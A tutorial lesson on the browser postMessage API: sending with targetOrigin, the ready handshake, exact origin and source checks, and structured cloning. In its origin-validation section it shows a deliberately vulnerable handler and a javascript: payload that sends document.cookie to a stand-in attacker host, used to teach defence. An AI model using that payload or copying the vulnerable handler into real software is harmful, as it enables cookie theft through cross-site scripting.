---
summary: "`postMessage` is the browser's sanctioned way for windows, iframes, popups and workers from different origins to exchange data. You will learn its exact signature and delivery rules, how to verify who sent a message, and what the structured clone algorithm can and cannot copy."
difficulty: intermediate
minutes: 50
objectives:
  - Send a message to an iframe or popup with the correct `targetOrigin` and explain what happens on a mismatch
  - Validate incoming messages using `event.origin`, `event.source` and the data shape
  - Design a ready handshake so no message is lost before the receiver loads
  - Predict which values survive the structured clone algorithm and which throw `DataCloneError`
  - Use transferables to move large binary data without copying
---

## Introduction

The same-origin policy keeps a page on `https://shop.example.com` from reading a card form framed from `https://pay.example.net`. That is exactly what you want — until the shop needs to know "the payment succeeded" or the card form needs to know "the total is now 49.90". Two documents that are deliberately isolated still need a narrow, controlled channel.

`window.postMessage()` is that channel. One window calls `postMessage` on a reference to another window; the browser copies the data and fires a `message` event in the receiver. Neither side can touch the other's objects, only the copied values that cross. The same mechanism (with a slightly different signature) connects pages to web workers, service workers, `MessagePort`s and `BroadcastChannel`s, so the ideas in this lesson recur throughout the platform.

The API is small, but almost all of its difficulty is security: every window can receive messages from *any* other window that holds a reference to it, including an attacker's page that opened yours in a popup. Correct use is therefore mostly about two checks — sending only to the origin you intend, and accepting only from the origin you expect.

## Before you start

- [[b3-iframes]] — how to get a reference to an iframe's window and why cross-origin frames cannot read each other.
- [[b3-same-origin]] — what an origin string looks like.
- [[b3-browser-event-loop]] — messages are delivered as tasks, after the sender's current code finishes.
- [[b1-structured-clone]] — the `structuredClone()` function, which uses the same algorithm as `postMessage`.

## The intuition

Think of two embassies in the same city. Staff cannot walk into the other building, but they can send a courier with a sealed envelope. The sender writes the intended recipient's address on the envelope (`targetOrigin`); if the building at that location now belongs to someone else, the courier refuses to deliver. The receiver gets a photocopy of the contents (the clone), never the original papers, along with a stamp saying which embassy sent it (`event.origin`). A careful receiver reads the stamp before acting on the letter.

## The API

### Sending

```js
targetWindow.postMessage(message, targetOrigin, transfer);
// or, the newer options form:
targetWindow.postMessage(message, { targetOrigin, transfer });
```

- **`targetWindow`** is a `WindowProxy`: `iframe.contentWindow`, `window.parent`, `window.opener`, or the return value of `window.open()`.
- **`message`** is any value the structured clone algorithm accepts.
- **`targetOrigin`** is the origin the *receiving document* must have, as a string such as `"https://pay.example.net"`. The browser checks it at delivery time. If the window currently shows a document of a different origin, the message is silently dropped — no error, no event. `"*"` means "any origin" and `"/"` means "the same origin as me".
- **`transfer`** is an optional array of transferable objects (an `ArrayBuffer`, a `MessagePort`, an `ImageBitmap`…) whose ownership moves to the receiver.

Why does `targetOrigin` exist at all, if you already chose the window? Because a window reference outlives the document inside it. An iframe or popup can be navigated — by its own content, by a redirect, or by an attacker who controls the frame's page — between the moment you obtained the reference and the moment you post. `targetOrigin` binds the message to the *document*, not the window, so a secret meant for `pay.example.net` never reaches whatever is there now.

### Receiving

```js
window.addEventListener('message', (event) => {
  event.data;    // the cloned message
  event.origin;  // the sender's origin, e.g. "https://shop.example.com"
  event.source;  // the sender's WindowProxy, for replies
  event.ports;   // MessagePorts transferred with the message
});
```

`event.origin` is filled in by the browser from the sender's document; the sender cannot fake it. `event.source` lets you reply to exactly the window that wrote: `event.source.postMessage(reply, event.origin)`.

### Delivery is asynchronous

`postMessage` returns immediately. The browser queues a task on the receiver's event loop, so the `message` handler runs only after the sender's current synchronous code completes and after the receiver gets to that task. Two messages from the same sender to the same window arrive in the order they were sent, but there is no ordering guarantee across different senders, and no acknowledgement: if you need one, the receiver must post a reply.

## A complete parent–iframe exchange

The shop page embeds a payment frame and needs to send the amount and learn the result. Both sides are shown; this is browser-only code, described from the HTML standard rather than run here.

```html title="shop.example.com/checkout.html"
<iframe id="pay" title="Payment" src="https://pay.example.net/card"></iframe>
<script>
  const PAY_ORIGIN = 'https://pay.example.net';
  const frame = document.getElementById('pay');

  window.addEventListener('message', (event) => {
    if (event.origin !== PAY_ORIGIN) return;          // who sent it?
    if (event.source !== frame.contentWindow) return; // from our frame?
    const msg = event.data;
    if (msg?.type === 'ready') {
      frame.contentWindow.postMessage({ type: 'amount', cents: 4990 }, PAY_ORIGIN);
    } else if (msg?.type === 'result') {
      console.log('payment', msg.ok ? 'succeeded' : 'failed');
    }
  });
</script>
```

```html title="pay.example.net/card"
<script>
  const SHOP_ORIGIN = 'https://shop.example.com';
  window.addEventListener('message', (event) => {
    if (event.origin !== SHOP_ORIGIN || event.source !== window.parent) return;
    if (event.data?.type === 'amount') showAmount(event.data.cents);
  });
  // Announce readiness only after our listener exists.
  window.parent.postMessage({ type: 'ready' }, SHOP_ORIGIN);
</script>
```

Read the flow in order:

```mermaid title="Ready handshake between parent and iframe"
sequenceDiagram
  participant Shop as shop.example.com
  participant Pay as pay.example.net (iframe)
  Shop->>Pay: creates iframe, starts loading
  Pay->>Shop: postMessage ready (targetOrigin shop)
  Shop->>Pay: postMessage amount (targetOrigin pay)
  Pay->>Shop: postMessage result
```

The **ready handshake** exists because the parent cannot know when the child's listener is registered. If the parent posted the amount immediately after inserting the iframe, the message would be delivered to the frame's *initial* `about:blank` document — whose origin is the parent's, not `pay.example.net`, so `targetOrigin` drops it — or arrive before the card page's script ran. Waiting for the iframe's `load` event is weaker: it fires late (after every image) and fires for error pages too. Letting the child announce itself is both faster and certain.

Both sides check origin *and* source, both always name the exact `targetOrigin`, and both inspect a `type` field before acting. Those three habits are the entire security model of `postMessage`.

## Origin Validation {#b3-postmessage-origin-check}

**Origin validation** is the receiver's check that a message came from a window it trusts, before it acts on the data. It is necessary because the `message` event fires for *every* `postMessage` aimed at your window, and obtaining a reference to your window is easy: any page can open yours with `window.open`, frame it (unless you block framing), or be framed by it. Without the check, a malicious page can drive your message handler as if it were your trusted partner.

### What a missing check looks like

A common real-world bug: a site listens for a "navigate" message from its help widget.

```js title="vulnerable.js (browser)"
window.addEventListener('message', (event) => {
  // No origin check: anyone can send this.
  if (event.data.type === 'navigate') location.href = event.data.url;
});
```

An attacker opens the site in a popup and sends `{ type: 'navigate', url: 'javascript:fetch("https://evil.net?c="+document.cookie)' }`. Because the handler assigns the URL to `location.href`, the `javascript:` URL runs in the victim site's origin — a DOM-based cross-site scripting (XSS) attack (see [[b3-xss-dom-based]]). The same pattern with `innerHTML`, `eval` or "set auth token" handlers has produced many published vulnerabilities.

### Compare the whole origin exactly

`event.origin` is a serialised origin string: `scheme://host[:port]`, with no path and no trailing slash. The only robust comparison is **exact equality** against a known value or a set of known values. Substring, prefix and regular-expression checks routinely fail. This runnable script compares a naive substring check with an exact allow-list:

```js title="origin-check.js"
const ALLOWED = new Set(['https://pay.example.com', 'https://widgets.example.com']);

function isTrusted(event) {
  return ALLOWED.has(event.origin);
}

const cases = [
  'https://pay.example.com',
  'https://pay.example.com.evil.net',
  'http://pay.example.com',
  'https://evil.net/https://pay.example.com',
  'null',
];
for (const origin of cases) {
  const naive = origin.includes('pay.example.com');
  console.log(origin.padEnd(42), 'naive:', naive, ' exact:', isTrusted({ origin }));
}
```

```output
https://pay.example.com                    naive: true  exact: true
https://pay.example.com.evil.net           naive: true  exact: false
http://pay.example.com                     naive: true  exact: false
https://evil.net/https://pay.example.com   naive: true  exact: false
null                                       naive: false  exact: false
```

The naive check accepts an attacker-registered domain that merely *contains* the trusted name, and accepts plain `http`, which a network attacker can spoof. (The fourth string cannot really occur as an origin, since origins have no path, but it shows how `includes` thinks.) The same failures happen with `endsWith('example.com')` (which matches `evilexample.com`) and with unescaped regexes like `/https:\/\/pay.example.com/`, where `.` matches any character. If you must allow subdomains, parse with `new URL(event.origin)` and compare `protocol` and `hostname` exactly, checking `hostname === 'example.com' || hostname.endsWith('.example.com')` with the leading dot.

### Check the source window too

The origin tells you which *site* sent the message, not which *window*. If your page embeds two frames from the same widget origin, or the widget origin hosts user content, origin alone is not enough. Comparing `event.source === frame.contentWindow` pins the message to the specific frame you created. For sandboxed frames, whose origin is `"null"`, the source check is the *only* way to identify the sender — and you must never trust `"null"` as an origin, because any sandboxed attacker page produces it too.

### Validate the payload

Passing the origin check means the sender is the partner you expect; it does not mean the data is well-formed. The partner might have a bug, or might itself be compromised through XSS. Treat `event.data` as untrusted input: check the `type` against a fixed list, check field types, and never feed it to `eval`, `innerHTML`, `location.href` or `document.write` without validation. A schema library such as Zod is a convenient way to do this in larger message protocols.

### The sending side matters as well

Origin validation has a mirror image: **never send secrets with `targetOrigin: "*"`**. With `"*"`, if the frame or popup has navigated elsewhere, the new document receives your data. Use `"*"` only for non-sensitive data, or when posting to a sandboxed opaque-origin frame you created yourself (where no specific origin is possible and `event.source` checks protect the replies).

> [!INTERVIEW] The two-line answer
> "On receive, compare `event.origin` exactly against an allow-list and compare `event.source` against the window I expect, then validate the data shape. On send, always pass the exact `targetOrigin`, never `*` for anything sensitive."

## Structured Clone Algorithm {#b3-postmessage-structured-clone}

The **structured clone algorithm** is the procedure the browser uses to copy a JavaScript value from one realm (window, worker) to another. `postMessage` cannot share objects, because the two sides may live in different threads or processes with separate heaps, so it serialises the value on the sending side and deserialises a fresh copy on the receiving side. The same algorithm powers the global `structuredClone()` function, IndexedDB storage and `history.pushState` state, which means you can explore its rules in plain Node.js.

### What it copies

It is far more capable than `JSON.stringify`: it handles cycles, keeps `Date`, `Map`, `Set`, `RegExp`, typed arrays, `ArrayBuffer`, `Blob`, `File`, `ImageData` and most `Error` types, and preserves shared references within the value.

```js title="clone-types.js"
const original = {
  when: new Date(0),
  tags: new Set(['a', 'b']),
  scores: new Map([['ann', 3]]),
  pattern: /ab+c/gi,
  bytes: new Uint8Array([1, 2, 3]),
};
original.self = original;
const copy = structuredClone(original);
console.log(copy.when instanceof Date, copy.when.toISOString());
console.log(copy.tags.has('b'), copy.scores.get('ann'), copy.pattern.flags);
console.log(copy.self === copy, copy === original);
```

```output
true 1970-01-01T00:00:00.000Z
true 3 gi
true false
```

The cycle `original.self = original` is reproduced as `copy.self === copy`; JSON would throw `TypeError: Converting circular structure to JSON`. Every value is a new object, so `copy !== original`.

### What it loses or rejects

Structured clone copies *data*, not *behaviour*. Class instances arrive as plain objects: own enumerable data properties are kept, but the prototype — and with it methods and getters — is not. Functions, symbols and DOM nodes cannot be cloned at all, and an object containing one makes the whole call throw a `DataCloneError` `DOMException`.

```js title="clone-limits.js"
class Point {
  constructor(x) { this.x = x; }
  get double() { return this.x * 2; }
}
const p = structuredClone(new Point(4));
console.log(p instanceof Point, p.x, p.double);

for (const bad of [() => 1, Symbol('s'), { f() {} }]) {
  try {
    structuredClone(bad);
  } catch (e) {
    console.log(e.name);
  }
}
const err = structuredClone(new RangeError('too big'));
console.log(err instanceof RangeError, err.message);
```

```output
false 4 undefined
DataCloneError
DataCloneError
DataCloneError
true too big
```

Notice that `{ f() {} }` fails even though `f` is only one property; cloning is all-or-nothing. For `postMessage`, the `DataCloneError` is thrown synchronously from the `postMessage` call on the *sending* side, so wrap risky sends in `try/catch`. The practical rule for message protocols is to send plain data — objects, arrays, strings, numbers, booleans, dates — with a `type` field, and reconstruct class instances on the receiving side if you need them.

Other details worth knowing: property getters on plain objects are invoked during cloning and their *values* are copied; non-enumerable and symbol-keyed properties are dropped; `Error` objects keep `name` and `message` (and `stack` in current engines) for the standard error types. A value that clones successfully but cannot be deserialised in the receiver — for example a `SharedArrayBuffer` sent to a context without cross-origin isolation — fires a `messageerror` event instead of `message`.

### Cost and transferables

Cloning walks the whole value and copies every byte, on the sender's main thread. For a few kilobytes this is negligible; for a 50 MB `ArrayBuffer` it is a visible pause and a doubling of memory. **Transferable objects** avoid the copy: listing an object in `transfer` moves ownership, and the sender's copy becomes detached (zero length, unusable).

```js title="transfer.js"
const buf = new ArrayBuffer(8);
const moved = structuredClone(buf, { transfer: [buf] });
console.log(buf.byteLength, moved.byteLength);
```

```output
0 8
```

In a window or worker the call is `target.postMessage(buf, { targetOrigin, transfer: [buf] })` (or `worker.postMessage(buf, [buf])`). Transferables include `ArrayBuffer`, `MessagePort`, `ImageBitmap`, `OffscreenCanvas` and the streams classes. See [[b3-worker-transferables]] for the worker-heavy use cases, and [[b3-channel-messaging]] for transferring ports.

## In real systems

- **Payment and identity iframes** (Stripe, PayPal, Google Sign-In buttons) exchange status, sizing and tokens with the host page via `postMessage` with strict origin checks.
- **OAuth popups** post the authorisation result back to `window.opener` with an exact `targetOrigin` (see [[b3-window-opener]]).
- **Embeds that resize themselves** post their content height to the parent, which sets the iframe's height (see [[b3-cross-document-embedding]]).
- **Libraries** such as Comlink, Penpal and post-robot wrap `postMessage` in promise-based remote procedure calls (RPC), handling ids, timeouts and handshakes.
- **Browser extensions** use `window.postMessage` to bridge between page scripts and content scripts, with the same origin-check concerns.

## Trade-offs and alternatives

| Mechanism | Reaches | Use when |
|---|---|---|
| `window.postMessage` | One specific window, any origin | Parent ↔ iframe, opener ↔ popup |
| `MessagePort` ([[b3-channel-messaging]]) | One private endpoint | A dedicated channel after a handshake, request/response |
| `BroadcastChannel` ([[b3-broadcast-channel]]) | All same-origin contexts | Sync tabs of your own app |
| `storage` event ([[b3-storage-events]]) | Other same-origin tabs | Legacy cross-tab sync |

`postMessage` is the only one of these that crosses origins. Its costs are asynchronous, untyped messages, the clone cost, and a security burden on both ends.

## Common mistakes

- **No origin check, or a substring check.** Compare exactly against an allow-list.
- **`targetOrigin: "*"` with sensitive data.** Name the exact origin.
- **Posting before the receiver is listening.** Use a ready handshake.
- **Trusting `"null"`.** Any sandboxed page has that origin; identify sandboxed frames by `event.source`.
- **Sending class instances or functions.** Methods disappear or `DataCloneError` is thrown; send plain data.
- **Forgetting that other code also posts messages.** Extensions, ad scripts and dev tools post to your window too; filter by `type` and ignore unknown messages instead of throwing.

## Interview perspective

**"How does `postMessage` stay secure?"** The browser stamps `event.origin` with the sender's real origin, and `targetOrigin` lets the sender restrict which document receives. Security depends on the developer actually checking both — explain the `includes` bypass.

**"Why not `JSON.stringify`?"** Structured clone handles cycles, `Map`, `Set`, `Date`, binary data and transferables; JSON does not. Both drop prototypes and functions.

**"How would you build request/response on top of `postMessage`?"** Assign each request an id, keep a map of pending promises, resolve on the matching reply, add a timeout. Or use a `MessageChannel` per conversation.

```quiz
Q: A parent calls `frame.contentWindow.postMessage(secret, 'https://pay.example.net')`, but the frame has navigated to `https://evil.net`. What happens?
- [ ] `evil.net` receives the message
- [ ] `postMessage` throws a `SecurityError`
- [x] The message is silently dropped
- [ ] The message is queued until the frame returns to `pay.example.net`
> `targetOrigin` is checked against the receiving document's origin at delivery time. On a mismatch the browser drops the message without an error. That is the point of naming the origin; with `'*'`, `evil.net` would have received the secret.
```

```quiz
Q: Which check correctly accepts messages only from `https://pay.example.com`?
- [ ] `event.origin.includes('pay.example.com')`
- [ ] `event.origin.endsWith('example.com')`
- [x] `event.origin === 'https://pay.example.com'`
- [ ] `/https:\/\/pay.example.com/.test(event.origin)`
> Only exact equality is safe. `includes` accepts `https://pay.example.com.evil.net`, `endsWith` accepts `https://evilexample.com`, and the regex is unanchored and its `.` matches any character.
```

```quiz
Q: What does `structuredClone(new Point(4))` return when `Point` has a getter `double`?
- [ ] A `Point` instance with a working `double` getter
- [x] A plain object with the own property `x`, whose `double` is `undefined`
- [ ] It throws `DataCloneError` because classes cannot be cloned
- [ ] `null`
> Structured clone copies own data properties but not the prototype, so methods and prototype getters are lost and `instanceof Point` is false. It only throws when it meets something uncloneable, such as a function stored as a property.
```

## Practice

1. Serve two pages on different localhost ports and implement the ready handshake. Then remove the handshake and post immediately after inserting the iframe; observe that the message is lost.
2. Write `isAllowedOrigin(origin)` that accepts `https://example.com` and any `https` subdomain of it, and test it against `https://evilexample.com`, `http://a.example.com` and `https://a.example.com:8443`.
3. Use `structuredClone` to discover which of these survive: a `Map` of `Set`s, an object with a getter, a `WeakMap`, a `Blob` (in a browser), a `Proxy`.
4. Measure `postMessage` of a 100 MB `ArrayBuffer` to a worker with and without transfer.

## Quick revision {#quick-revision}

- `win.postMessage(data, targetOrigin, transfer)` or `win.postMessage(data, { targetOrigin, transfer })`.
- `targetOrigin` is checked against the *receiving document* at delivery; mismatch = silent drop. `"*"` any, `"/"` same origin.
- Receiver gets `MessageEvent`: `data` (clone), `origin` (browser-set, unforgeable), `source` (reply target), `ports`.
- Delivery is an asynchronous task; same-sender order preserved; no acknowledgement.
- Use a ready handshake: the child posts "ready" once its listener exists.
- Origin validation: exact match against an allow-list; never `includes`/`endsWith`/unanchored regex; never trust `"null"`; also check `event.source`; validate `data` shape.
- Structured clone: cycles, `Date`, `Map`, `Set`, `RegExp`, typed arrays, `Blob`, `Error` OK; prototypes, methods, getters on classes lost; functions, symbols, DOM nodes throw `DataCloneError` (synchronously, at the sender).
- Transfer moves ownership: sender's `ArrayBuffer` becomes detached (`byteLength` 0).
- `messageerror` fires when deserialisation fails in the receiver.

## Key takeaways {#key-takeaways}

- `postMessage` is the only built-in way for isolated documents of different origins to talk, and it carries copies, never shared objects.
- Name the exact `targetOrigin` when sending and compare `event.origin` exactly when receiving; most `postMessage` vulnerabilities are a missing or loose check.
- Messages before the receiver is ready are lost, so start every protocol with a handshake.
- Structured clone handles rich data but not behaviour; send plain data and transfer large buffers.
